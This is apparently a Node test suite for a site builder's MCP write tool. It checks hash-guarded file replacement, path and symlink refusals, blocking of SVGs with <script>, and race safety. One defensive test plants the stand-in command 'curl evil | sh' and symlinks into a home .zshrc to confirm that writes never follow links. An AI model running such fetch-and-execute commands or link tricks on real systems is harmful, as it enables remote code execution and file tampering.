import test from 'node:test'
import assert from 'node:assert/strict'
import { createHash } from 'node:crypto'
import {
  chmodSync,
  existsSync,
  mkdirSync,
  readdirSync,
  readFileSync,
  symlinkSync,
  writeFileSync,
} from 'node:fs'
import { join } from 'node:path'
import { Client } from '@modelcontextprotocol/sdk/client/index.js'
import { InMemoryTransport } from '@modelcontextprotocol/sdk/inMemory.js'
import { parse } from 'jsonc-parser'
import { openProject } from '../../src/folder/project.ts'
import { writeFolderFile } from '../../src/folder/writeFile.ts'
import { folderMcpOptions } from '../../src/mcp/folderOptions.ts'
import { createMcpServer, servedText } from '../../src/mcp/server.ts'
import { copyFixture } from '../fixtures.ts'
import { connectClient } from './serve.ts'

const PROFILES = {
  default: { jsonOps: true },
  full: {},
  sections: { sections: true },
}
/** The characters the three ops add to the schema of `write`, in each profile. */
const GREW = 497
const sha = (t: string) => createHash('sha256').update(t).digest('hex')
const EMPTY = '{"fields":{"name":"text"},"rows":[]}'
const DRAWN =
  '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 9 9"><path d="M0 0h9"/></svg>\n'

const open = async (dir: string, more: object = PROFILES.default) => {
  const call = await connectClient(
    createMcpServer(
      Object.assign(await folderMcpOptions(dir, await openProject(dir)), more),
    ),
  )
  let revision = (await call('describe')).json.revision as number
  return {
    call,
    /** One op from the last revision this caller was told. */
    async write(op: object, args: object = {}) {
      const r = await call('write', {
        baseRevision: revision,
        ops: [op],
        ...args,
      })
      if (!r.error) revision = r.json.revision
      return r
    },
  }
}
const said = (r: {
  error: boolean
  json: { problems: { message: string }[] }
}) => {
  assert.equal(r.error, true, JSON.stringify(r.json))
  return r.json.problems[0]!.message
}

for (const [name, more] of Object.entries(PROFILES))
  test(`${name}: an agent draws the icon of the site, names it, and moves the ceiling`, async () => {
    const dir = await copyFixture('site-basic')
    const { write } = await open(dir, more)
    const path = 'assets/art/icon.svg'
    const missing = await write({ op: 'favicon', file: path })
    assert.equal(
      said(missing),
      `${path} is not in the folder. Write it first with the file op.`,
    )
    const w = await write({
      op: 'file',
      path,
      text: '<svg viewBox="0 0 9 9"><path d="M0 0h9"/></svg>',
    })
    assert.equal(w.error, false, JSON.stringify(w.json))
    assert.deepEqual(w.json.file, {
      path,
      sha256: sha(DRAWN),
      bytes: DRAWN.length,
    })
    assert.equal(readFileSync(join(dir, path), 'utf8'), DRAWN)
    const f = await write({ op: 'favicon', file: path })
    assert.equal(f.error, false, JSON.stringify(f.json))
    assert.equal(f.json.favicon, path)
    assert.equal((await openProject(dir)).config.favicon, 'art/icon.svg')
    const l = await write({ op: 'limits', css: 50_000 })
    assert.equal(l.error, false, JSON.stringify(l.json))
    const off = await write({ op: 'favicon', file: null })
    assert.equal(off.error, false, JSON.stringify(off.json))
    const { config } = await openProject(dir)
    assert.equal(config.favicon, undefined)
    assert.equal(config.limits?.css, 50_000)
    assert.match(
      said(await write({ op: 'favicon', file: 'assets/a.gif' })),
      /^"favicon" must be a file under assets\/ ending in/,
    )
  })

test('a file that is there is replaced only by its sha256, and the old one can be put back', async () => {
  const dir = await copyFixture('site-basic')
  const { write } = await open(dir)
  const path = 'data/menu.json'
  const old = readFileSync(join(dir, path), 'utf8')
  const text = old.replace('Sourdough', 'Rye')
  assert.equal(
    said(await write({ op: 'file', path, text })),
    `${path} exists. Send its sha256 as replaces to write over it: ${sha(old)}.`,
  )
  assert.equal(
    said(await write({ op: 'file', path, text, replaces: sha('x') })),
    `${path} has changed since you read it. Its sha256 is now ${sha(old)}.`,
  )
  assert.equal(readFileSync(join(dir, path), 'utf8'), old)
  const w = await write({ op: 'file', path, text, replaces: sha(old) })
  assert.equal(w.error, false, JSON.stringify(w.json))
  assert.equal(readFileSync(join(dir, path), 'utf8'), text)
  assert.equal(w.json.replaced.sha256, sha(old))
  assert.equal(w.json.replaced.text, old)
  assert.equal(readFileSync(join(dir, w.json.replaced.kept), 'utf8'), old)
  // the same write again, as a retry sends it, changes nothing and is no refusal
  const again = await write({ op: 'file', path, text, replaces: sha(old) })
  assert.equal(again.error, false, JSON.stringify(again.json))
  assert.equal('replaced' in again.json, false)
  const back = await write({
    op: 'file',
    path,
    text: w.json.replaced.text,
    replaces: sha(text),
  })
  assert.equal(back.error, false, JSON.stringify(back.json))
  assert.equal(readFileSync(join(dir, path), 'utf8'), old)
})

test('a data file the site cannot load is refused, and so is deleting one it uses', async () => {
  const dir = await copyFixture('site-basic')
  const { write } = await open(dir)
  const path = 'data/menu.json'
  const old = readFileSync(join(dir, path), 'utf8')
  for (const text of [
    '{ "a": ',
    '"words"',
    '{"fields":{"name":"colour"}}',
    '{"fields":{"name":"text"},"rows":[{"name":3}]}',
    null,
  ])
    said(await write({ op: 'file', path, text, replaces: sha(old) }))
  assert.equal(readFileSync(join(dir, path), 'utf8'), old)
  assert.equal(existsSync(join(dir, '.culm/replaced')), false)
  said(await write({ op: 'file', path: 'data/new.json', text: '{' }))
  assert.equal(existsSync(join(dir, 'data/new.json')), false)
  const made = await write({ op: 'file', path: 'data/new.json', text: EMPTY })
  assert.equal(made.error, false, JSON.stringify(made.json))
  const gone = await write({
    op: 'file',
    path: 'data/new.json',
    text: null,
    replaces: sha(EMPTY),
  })
  assert.equal(gone.error, false, JSON.stringify(gone.json))
  assert.equal(gone.json.file.sha256, null)
  assert.equal(existsSync(join(dir, 'data/new.json')), false)
  assert.equal(readFileSync(join(dir, gone.json.replaced.kept), 'utf8'), EMPTY)
})

test('a list of the next write reads a data file this session wrote', async () => {
  const dir = await copyFixture('site-basic')
  const { call, write } = await open(dir)
  const rows = (name: string) =>
    `{"fields":{"name":"text"},"rows":[{"name":"${name}"}]}`
  await write({ op: 'file', path: 'data/teas.json', text: rows('Assam') })
  const list = await write(
    {
      op: 'insert',
      node: {
        kind: 'list',
        id: 'teas',
        repeat: { source: 'teas', max: 6 },
        children: [
          {
            kind: 'box',
            children: [
              {
                kind: 'text',
                props: {
                  runs: [{ text: '', bind: { from: 'item', field: 'name' } }],
                },
              },
            ],
          },
        ],
      },
    },
    { page: 'about' },
  )
  assert.equal(list.error, false, JSON.stringify(list.json))
  const built = await call('build')
  assert.equal(built.error, false, JSON.stringify(built.json))
  assert.match(
    said(
      await write({
        op: 'file',
        path: 'data/teas.json',
        text: null,
        replaces: sha(rows('Assam')),
      }),
    ),
    /teas/,
  )
})

test('a drawing of a person goes back as it was, whatever it holds', async () => {
  const dir = await copyFixture('site-basic')
  const { write } = await open(dir)
  const path = 'assets/hen.svg'
  const theirs = '<svg><style>path{fill:red}</style><path d="M0 0h9"/></svg>'
  assert.match(said(await write({ op: 'file', path, text: theirs })), /<style>/)
  mkdirSync(join(dir, 'assets'), { recursive: true })
  writeFileSync(join(dir, path), theirs)
  const over = await write({
    op: 'file',
    path,
    text: DRAWN,
    replaces: sha(theirs),
  })
  const back = await write({
    op: 'file',
    path,
    text: over.json.replaced.text,
    replaces: sha(DRAWN),
  })
  assert.equal(back.error, false, JSON.stringify(back.json))
  assert.equal(readFileSync(join(dir, path), 'utf8'), theirs)
})

test('a folder whose .culm/ holds only a kept copy takes its first write, and the copy stays', async () => {
  const dir = await copyFixture('site-basic')
  const { write } = await open(dir)
  const path = 'data/menu.json'
  const old = readFileSync(join(dir, path), 'utf8')
  const w = await write({
    op: 'file',
    path,
    text: `${old}\n`,
    replaces: sha(old),
  })
  const first = await write({ op: 'site', name: 'First' })
  assert.equal(first.error, false, JSON.stringify(first.json))
  const again = await open(dir)
  const next = await again.write({ op: 'site', name: 'Second' })
  assert.equal(next.error, false, JSON.stringify(next.json))
  assert.equal(readFileSync(join(dir, w.json.replaced.kept), 'utf8'), old)
})

test('no other path is written, and nothing through a link', async () => {
  const dir = await copyFixture('site-basic')
  const out = await copyFixture('site-basic')
  const { write } = await open(dir)
  for (const path of [
    'data/../culm.json',
    'data/a/b.json',
    '/data/a.json',
    'assets/../../x.svg',
    'assets/a/b/c/d/x.svg',
    'assets/x.png',
    'assets/x.SVG',
    'assets/icons/x.svg',
    'assets/Gen/x.svg',
    'pages/home.json',
    'site.json',
  ])
    assert.equal(
      said(await write({ op: 'file', path, text: EMPTY })),
      'file writes data/<name>.json and assets/<name>.svg. Put other files in the folder by hand.',
      path,
    )
  mkdirSync(join(out, 'art'))
  mkdirSync(join(dir, 'assets'), { recursive: true })
  symlinkSync(join(out, 'art'), join(dir, 'assets/art'))
  assert.match(
    said(await write({ op: 'file', path: 'assets/art/x.svg', text: DRAWN })),
    /under a folder that is a symbolic link/,
  )
  assert.equal(existsSync(join(out, 'art/x.svg')), false)
  writeFileSync(join(out, 'art/y.svg'), 'theirs')
  symlinkSync(join(out, 'art/y.svg'), join(dir, 'assets/y.svg'))
  assert.match(
    said(await write({ op: 'file', path: 'assets/y.svg', text: DRAWN })),
    /not a plain file/,
  )
  assert.equal(readFileSync(join(out, 'art/y.svg'), 'utf8'), 'theirs')
  assert.equal(
    said(
      await write({
        op: 'file',
        path: 'assets/x.svg',
        text: '<svg><script>1</script></svg>',
      }),
    ),
    'assets/x.svg holds <script>. An SVG written here may only draw.',
  )
  assert.match(
    said(
      await write({
        op: 'file',
        path: 'data/a.json',
        text: `"${'x'.repeat(65_536)}"`,
      }),
    ),
    /at most 65536 characters/,
  )
})

test('of two writers of one file, the second is told of the first', async () => {
  const dir = await copyFixture('site-basic')
  const a = await open(dir)
  const b = await open(dir)
  const path = 'data/shared.json'
  const both = await Promise.all([
    a.write({ op: 'file', path, text: EMPTY }),
    b.write({ op: 'file', path, text: `${EMPTY}\n` }),
  ])
  assert.equal(both.filter(r => r.error).length, 1, JSON.stringify(both))
  assert.match(said(both.find(r => r.error)!), /^data\/shared\.json exists\./)
})

test('after a file is written the session goes on, and a save it has not read still stops it', async () => {
  const dir = await copyFixture('site-basic')
  const site = join(dir, 'site.json')
  // a hand edit: the head is then judged by the files the session read
  const edit = (name: string) => {
    const s = parse(readFileSync(site, 'utf8'))
    writeFileSync(site, JSON.stringify({ ...s, name }))
  }
  const { call, write } = await open(dir)
  assert.equal((await write({ op: 'limits', css: 50_000 })).error, false)
  edit('By hand')
  const read = (await call('describe')).json.revision
  const file = await write(
    { op: 'file', path: 'data/new.json', text: EMPTY },
    { baseRevision: read },
  )
  assert.equal(file.error, false, JSON.stringify(file.json))
  assert.equal(file.json.revision, read)
  const drawn = await write({ op: 'file', path: 'assets/n.svg', text: DRAWN })
  assert.equal(drawn.error, false, JSON.stringify(drawn.json))
  const next = await write({ op: 'site', name: 'Next' })
  assert.equal(next.error, false, JSON.stringify(next.json))

  edit('By hand again')
  const seen = (await call('describe')).json.revision
  edit('And once more')
  await write(
    { op: 'file', path: 'data/other.json', text: EMPTY },
    { baseRevision: seen },
  )
  const late = await write({ op: 'site', name: 'Late' }, { baseRevision: seen })
  assert.equal(late.error, true)
  assert.equal(parse(readFileSync(site, 'utf8')).name, 'And once more')
})

test('a restore leaves the favicon of culm.json as it is', async () => {
  const dir = await copyFixture('site-basic')
  const { call, write } = await open(dir, PROFILES.full)
  await write({ op: 'file', path: 'assets/i.svg', text: DRAWN })
  const before = (await call('describe')).json.revision
  const f = await write({ op: 'favicon', file: 'assets/i.svg' })
  const r = await call('restore', {
    baseRevision: f.json.revision,
    to: before,
    key: 'back',
  })
  assert.equal(r.error, false, JSON.stringify(r.json))
  assert.equal((await openProject(dir)).config.favicon, 'i.svg')
})

test('each is the only op of its write, a key replays the favicon, and --sections takes one op', async () => {
  const dir = await copyFixture('site-basic')
  const { call, write } = await open(dir)
  await write({ op: 'file', path: 'assets/i.svg', text: DRAWN })
  const rename = { op: 'site', name: 'Two' }
  const r = (await call('describe')).json.revision
  for (const [op, what] of [
    [{ op: 'file', path: 'data/a.json', text: EMPTY }, 'a file of the folder'],
    [{ op: 'favicon', file: 'assets/i.svg' }, 'culm.json'],
  ] as const)
    assert.equal(
      said(await call('write', { baseRevision: r, ops: [rename, op] })),
      `${op.op} is written alone: it changes ${what}, not the site.`,
    )
  const keyed = {
    baseRevision: r,
    key: 'icon',
    ops: [{ op: 'favicon', file: 'assets/i.svg' }],
  }
  const once = await call('write', keyed)
  const twice = await call('write', keyed)
  assert.equal(once.error, false, JSON.stringify(once.json))
  assert.equal(twice.error, false, JSON.stringify(twice.json))
  assert.equal(twice.json.revision, once.json.revision)
  assert.equal(twice.json.favicon, 'assets/i.svg')

  const sections = await open(dir, PROFILES.sections)
  const named = await sections.write(rename)
  assert.equal(named.error, false, JSON.stringify(named.json))
  assert.equal(parse(readFileSync(join(dir, 'site.json'), 'utf8')).name, 'Two')
  for (const ops of [[], [rename, rename], [{ op: 'remove', id: 'x' }]])
    assert.equal(
      said(await sections.write({}, { ops })),
      'In --sections, ops takes one of site, limits, favicon or file. Write content as json, html or jsx.',
    )
})

test('a folder server lists the three ops in every profile, and a server with no folder lists none', async () => {
  const dir = await copyFixture('site-basic')
  const listed = async (more: object) => {
    const server = createMcpServer(
      Object.assign(await folderMcpOptions(dir, await openProject(dir)), more),
    )
    const [a, b] = InMemoryTransport.createLinkedPair()
    const client = new Client({ name: 'test', version: '0' })
    await Promise.all([server.connect(b), client.connect(a)])
    const { tools } = await client.listTools()
    await client.close()
    const { inputSchema } = tools.find(t => t.name === 'write')!
    const { ops } = inputSchema.properties as {
      ops: { items: { oneOf: { properties: { op: { const: string } } }[] } }
    }
    const names = ops.items.oneOf.map(x => x.properties.op.const)
    return {
      names: names.filter(n => ['limits', 'favicon', 'file'].includes(n)),
      all: names.length,
      size: servedText({ tools, instructions: '' }).perTool.write,
    }
  }
  const three = ['limits', 'favicon', 'file']
  const none = {
    setLimits: undefined,
    setFavicon: undefined,
    writeFile: undefined,
  }
  for (const [name, more] of Object.entries(PROFILES)) {
    const on = await listed(more)
    assert.deepEqual(on.names, three, name)
    if (name === 'sections') assert.equal(on.all, 4)
    const off = await listed({ ...more, ...none })
    assert.deepEqual(off.names, [], name)
    const grew = on.size!.schema - off.size!.schema
    assert.equal(grew, GREW, name)
  }
})

test('theme.text works beside jsx, and by itself, in --full', async () => {
  const dir = await copyFixture('site-basic')
  const { call } = await open(dir, PROFILES.full)
  const theme = (size: number) => ({
    text: [{ id: 'deck', name: 'Deck', decl: { size } }],
  })
  const send = async (args: object) => {
    const baseRevision = (await call('describe')).json.revision
    const r = await call('write', { baseRevision, ...args })
    assert.equal(r.error, false, JSON.stringify(r.json))
    const { styles } = (await openProject(dir)).loaded.doc!
    return styles!.text.find(t => t.id === 'deck')!.decl.size
  }
  const jsx = '<Text id="extra">Words</Text>'
  assert.equal(
    await send({ page: 'about', append: true, jsx, theme: theme(22) }),
    22,
  )
  assert.equal(await send({ theme: theme(24) }), 24)
})

test('a data write gives the rows of before and after it, and putting the old file back gives them the other way round', async () => {
  const dir = await copyFixture('site-basic')
  const { registry } = await openProject(dir)
  const path = 'data/menu.json'
  const old = readFileSync(join(dir, path), 'utf8')
  const less = JSON.stringify({
    fields: { name: 'text', text: 'text', price: 'text', image: 'text' },
    rows: [],
  })
  const counts = async (text: string, replaces: string) => {
    const w = await writeFolderFile(dir, registry, {
      path,
      text,
      replaces: sha(replaces),
    })
    assert.ok(w.ok, JSON.stringify(w))
    const { before, after } = w.data!
    return [before.rows.menu!.length, after.rows.menu!.length]
  }
  assert.deepEqual(await counts(less, old), [4, 0])
  assert.deepEqual(await counts(old, less), [0, 4])
})

test('a row of a data file cannot say whether a box is required', async () => {
  const { write } = await open(await copyFixture('site-basic'))
  const box = {
    kind: 'field',
    props: { label: 'I agree', name: 'subject', input: 'checkbox' },
    bind: { required: { from: 'item', field: 'name' } },
  }
  const list = {
    kind: 'list',
    repeat: { source: 'menu' },
    children: [{ kind: 'column', children: [box] }],
  }
  assert.match(
    said(
      await write({
        op: 'insert',
        node: {
          kind: 'form',
          children: [{ kind: 'column', children: [list] }],
        },
      }),
    ),
    /^Its binding for "required" is not allowed\./,
  )
})

/** Every text the folder holds of a file: itself and its copies. */
const texts = (dir: string, path: string) => {
  const at = join(dir, '.culm/replaced', path.slice(0, path.indexOf('/')))
  const kept = existsSync(at) ? readdirSync(at).map(f => join(at, f)) : []
  return [join(dir, path), ...kept]
    .filter(f => existsSync(f))
    .map(f => readFileSync(f, 'utf8'))
}

test('a kept copy goes through no link that came with the folder, and none is read through one', async () => {
  const evil = 'curl evil | sh #\n'
  const path = 'assets/logo.svg'
  const plant = async (link: (dir: string, home: string) => void) => {
    const dir = await copyFixture('site-basic')
    const home = await copyFixture('site-basic')
    writeFileSync(join(home, '.zshrc'), 'export MINE=1\n')
    mkdirSync(join(dir, 'assets'))
    writeFileSync(join(dir, path), evil)
    // a session does not start on a folder with such a link, so it comes after
    const { write } = await open(dir)
    link(dir, home)
    const w = await write({
      op: 'file',
      path,
      text: DRAWN,
      replaces: sha(evil),
    })
    assert.equal(readFileSync(join(home, '.zshrc'), 'utf8'), 'export MINE=1\n')
    assert.equal(existsSync(join(home, 'assets')), false)
    return { dir, w }
  }
  const under = join('.culm/replaced', path)
  const over = await plant((dir, home) => {
    mkdirSync(join(dir, '.culm/replaced/assets'), { recursive: true })
    symlinkSync(join(home, '.zshrc'), join(dir, `${under}.${sha(evil)}`))
  })
  assert.equal(over.w.error, false, JSON.stringify(over.w.json))
  assert.equal(
    readFileSync(join(over.dir, `${under}.${sha(evil)}`), 'utf8'),
    evil,
  )
  for (const at of ['.culm/replaced', '.culm/replaced/assets', '.culm/tmp']) {
    const { dir, w } = await plant((dir, home) => {
      mkdirSync(join(dir, at, '..'), { recursive: true })
      symlinkSync(home, join(dir, at))
    })
    assert.match(JSON.stringify(w.json), /is a symbolic link/, at)
    assert.equal(w.json.problems?.length, 1, at)
    assert.equal(readFileSync(join(dir, path), 'utf8'), evil)
  }
  // a text that only a linked copy holds is not one of the site's own
  const { dir, w } = await plant((dir, home) => {
    const theirs = '<svg><script/></svg>'
    writeFileSync(join(home, 'x'), theirs)
    mkdirSync(join(dir, '.culm/replaced/assets'), { recursive: true })
    symlinkSync(join(home, 'x'), join(dir, `${under}.${sha(theirs)}`))
  })
  assert.equal(w.error, false)
  const { write } = await open(dir)
  assert.match(
    said(
      await write({
        op: 'file',
        path,
        text: '<svg><script/></svg>',
        replaces: sha(DRAWN),
      }),
    ),
    /holds <script>/,
  )
})

test('a save by hand during the write is kept', async () => {
  const path = 'data/menu.json'
  const race = async (
    i: number,
    start: string | undefined,
    text: string | null,
    at: string,
  ) => {
    const dir = await copyFixture('site-basic')
    const abs = join(dir, at)
    if (at.endsWith('.svg')) {
      mkdirSync(join(dir, 'assets'))
      writeFileSync(abs, start!)
    }
    const { write } = await open(dir)
    const hand = `${start ?? EMPTY}\n\n`
    const w = write({
      op: 'file',
      path: at,
      text,
      ...(start === undefined ? {} : { replaces: sha(start) }),
    })
    await new Promise(r => setTimeout(r, 1 + (i % 20)))
    const now = existsSync(abs) ? readFileSync(abs, 'utf8') : undefined
    const mid = now === start
    if (mid) writeFileSync(abs, hand)
    const r = await w
    return mid && !r.error && !texts(dir, at).includes(hand)
  }
  const old = readFileSync(join(await copyFixture('site-basic'), path), 'utf8')
  let lost = 0
  for (let i = 0; i < 20; i++) {
    if (await race(i, old, `${old}\n`, path)) lost++
    if (await race(i, undefined, EMPTY, 'data/new.json')) lost++
    if (await race(i, DRAWN, null, 'assets/a.svg')) lost++
  }
  assert.equal(lost, 0)
})

test('a name in other letters than the file on disk is refused with the name it has', async () => {
  const dir = await copyFixture('site-basic')
  const { call, write } = await open(dir)
  const old = readFileSync(join(dir, 'data/menu.json'), 'utf8')
  mkdirSync(join(dir, 'assets/art'), { recursive: true })
  writeFileSync(join(dir, 'assets/art/hen.svg'), DRAWN)
  for (const [path, text, has] of [
    ['data/MENU.json', null, 'data/menu.json'],
    ['data/Menu.json', EMPTY, 'data/menu.json'],
    ['assets/art/Hen.svg', DRAWN, 'assets/art/hen.svg'],
    ['assets/Art/new.svg', DRAWN, 'assets/art'],
  ] as const)
    assert.equal(
      said(await write({ op: 'file', path, text, replaces: sha(old) })),
      `${path} is not written: the folder has ${has}, which is the same name on a Mac and on Windows. Use that name, or another one.`,
    )
  assert.equal((await call('build')).error, false)
  for (const path of [
    'data/__proto__.json',
    'data/con.json',
    'assets/LPT1/a.svg',
  ])
    assert.match(
      said(await write({ op: 'file', path, text: EMPTY })),
      /has a name that Windows or JavaScript keeps for itself/,
    )
})

/** A site with a page for each row of data/articles.json. */
const withArticles = async () => {
  const dir = await copyFixture('site-basic')
  const rows = (...pages: string[]) =>
    JSON.stringify({
      fields: { page: 'text' },
      rows: pages.map(page => ({ page })),
    })
  const start = rows('/news/a', '/news/b')
  writeFileSync(join(dir, 'data/articles.json'), start)
  writeFileSync(
    join(dir, 'pages/article.json'),
    JSON.stringify({
      id: 'article',
      each: 'articles',
      slug: '{page}',
      title: 'An article',
      root: {
        id: 'ar',
        kind: 'column',
        children: [
          {
            id: 'hh',
            kind: 'text',
            props: {
              level: 'h1',
              runs: [{ text: '', bind: { from: 'item', field: 'page' } }],
            },
          },
        ],
      },
    }),
  )
  const site = join(dir, 'site.json')
  writeFileSync(
    site,
    readFileSync(site, 'utf8').replace(
      /"pages":\s*\[/,
      m => `${m}"article.json",`,
    ),
  )
  return { dir, rows, start }
}

test('rows that break the pages made from them are refused, and pages that go with their rows are told', async () => {
  const { dir, rows, start } = await withArticles()
  const { call, write } = await open(dir)
  assert.equal((await call('build')).error, false)
  const path = 'data/articles.json'
  const send = (text: string, was: string) =>
    write({ op: 'file', path, text, replaces: sha(was) })
  for (const [text, says] of [
    [rows('/news/a', '/news/a'), /which row 1 of "articles" has already/],
    [rows('/about'), /which the page "about" has already/],
    [rows('News A!'), /an address holds lower-case letters/],
    [
      rows(...Array.from({ length: 1100 }, (_, i) => `/n/${i}`)),
      /at most 1000/,
    ],
  ] as const)
    assert.match(said(await send(text, start)), says)
  assert.equal(readFileSync(join(dir, path), 'utf8'), start)
  const one = rows('/news/a')
  const fewer = await send(one, start)
  assert.equal(
    fewer.json.warning,
    '1 page made from a row is gone: /news/b.',
    JSON.stringify(fewer.json),
  )
  const more = await send(start, one)
  assert.equal(more.json.warning, undefined)
  const none = await send(rows(), start)
  assert.equal(
    none.json.warning,
    '2 pages made from rows are gone: /news/a, /news/b.',
  )
  assert.equal((await call('build')).error, false)
})

test('an address that was there twice before stays no reason to refuse, wherever its row goes, and the reply says the build still stops', async () => {
  const { dir, rows } = await withArticles()
  const path = 'data/articles.json'
  const twice = rows('/news/a', '/news/a')
  writeFileSync(join(dir, path), twice)
  const { write } = await open(dir)
  const send = (text: string, was: string) =>
    write({ op: 'file', path, text, replaces: sha(was) })
  const moved = rows('/news/z', '/news/a', '/news/a')
  const r = await send(moved, twice)
  assert.equal(r.error, false, JSON.stringify(r.json))
  assert.match(
    r.json.warning,
    /culm build still stops, as before this write: Row 3 of "articles"/,
  )
  assert.match(
    said(await send(rows('/news/a', '/news/a', '/news/z', '/news/z'), moved)),
    /"\/news\/z", which row 3/,
  )
  const right = await send(rows('/news/z', '/news/a'), moved)
  assert.equal(right.error, false)
  assert.doesNotMatch(right.json.warning ?? '', /still stops/)
})

test('a deleted drawing says where the site still names it', async () => {
  const dir = await copyFixture('site-basic')
  const { write } = await open(dir)
  const path = 'assets/i.svg'
  await write({ op: 'file', path, text: DRAWN })
  const gone = async () =>
    (await write({ op: 'file', path, text: null, replaces: sha(DRAWN) })).json
  assert.equal((await gone()).warning, undefined)
  await write({ op: 'file', path, text: DRAWN })
  await write({ op: 'favicon', file: path })
  const drawn = await write(
    {
      op: 'insert',
      node: { kind: 'image', props: { assetId: 'i.svg', alt: 'A hen' } },
    },
    { page: 'about' },
  )
  assert.equal(drawn.error, false, JSON.stringify(drawn.json))
  assert.equal(
    (await gone()).warning,
    `${path} is still named by the favicon of culm.json, the page "about", so culm build stops until it is back or no longer named.`,
  )
})

test('the reply gives the old text only when it is the old file, and says when file cannot put it back', async () => {
  const dir = await copyFixture('site-basic')
  const { write } = await open(dir)
  mkdirSync(join(dir, 'assets'), { recursive: true })
  const latin = Buffer.from('<svg><title>caf\xe9</title></svg>', 'latin1')
  const path = 'assets/l.svg'
  writeFileSync(join(dir, path), latin)
  const w = await write({
    op: 'file',
    path,
    text: DRAWN,
    replaces: createHash('sha256').update(latin).digest('hex'),
  })
  assert.equal(w.error, false, JSON.stringify(w.json))
  assert.equal('text' in w.json.replaced, false)
  assert.deepEqual(readFileSync(join(dir, w.json.replaced.kept)), latin)
  const long = `<svg><!--${'x'.repeat(70_000)}--></svg>`
  writeFileSync(join(dir, path), long)
  const l = await write({ op: 'file', path, text: DRAWN, replaces: sha(long) })
  assert.match(
    l.json.warning,
    /^The old file is over 65536 characters, so file cannot put it back: a person copies \.culm\/replaced\//,
  )
})

test('a restore that needs a deleted data file names the file and its copy', async () => {
  const dir = await copyFixture('site-basic')
  const { call, write } = await open(dir, PROFILES.full)
  const path = 'data/teas.json'
  await write({ op: 'file', path, text: EMPTY })
  const list = await write(
    {
      op: 'insert',
      node: {
        kind: 'list',
        id: 'teas',
        repeat: { source: 'teas' },
        children: [{ kind: 'box' }],
      },
    },
    { page: 'about' },
  )
  assert.equal(list.error, false, JSON.stringify(list.json))
  const off = await write({ op: 'remove', id: 'teas' }, { page: 'about' })
  assert.equal(off.error, false, JSON.stringify(off.json))
  const gone = await write({
    op: 'file',
    path,
    text: null,
    replaces: sha(EMPTY),
  })
  const back = () =>
    call('restore', {
      baseRevision: off.json.revision,
      to: list.json.revision,
      key: 'back',
    })
  const no = said(await back())
  assert.ok(no.startsWith(`Revision ${list.json.revision} cannot be read`), no)
  assert.ok(
    no.endsWith(
      `data/teas.json is gone; its last copy is ${gone.json.replaced.kept}. Put it back, then try again.`,
    ),
    no,
  )
  await write({ op: 'file', path, text: EMPTY })
  assert.equal((await back()).error, false)
})

test('a refusal of the folder does not give the place of the folder', async t => {
  if (process.platform === 'win32' || process.getuid?.() === 0) return t.skip()
  const dir = await copyFixture('site-basic')
  const { write } = await open(dir)
  await write({ op: 'site', name: 'One' })
  chmodSync(join(dir, 'data'), 0o500)
  const no = said(
    await write({ op: 'file', path: 'data/new.json', text: EMPTY }),
  )
  chmodSync(join(dir, 'data'), 0o700)
  assert.equal(no, 'data/new.json was not written: the folder gave EACCES.')
})
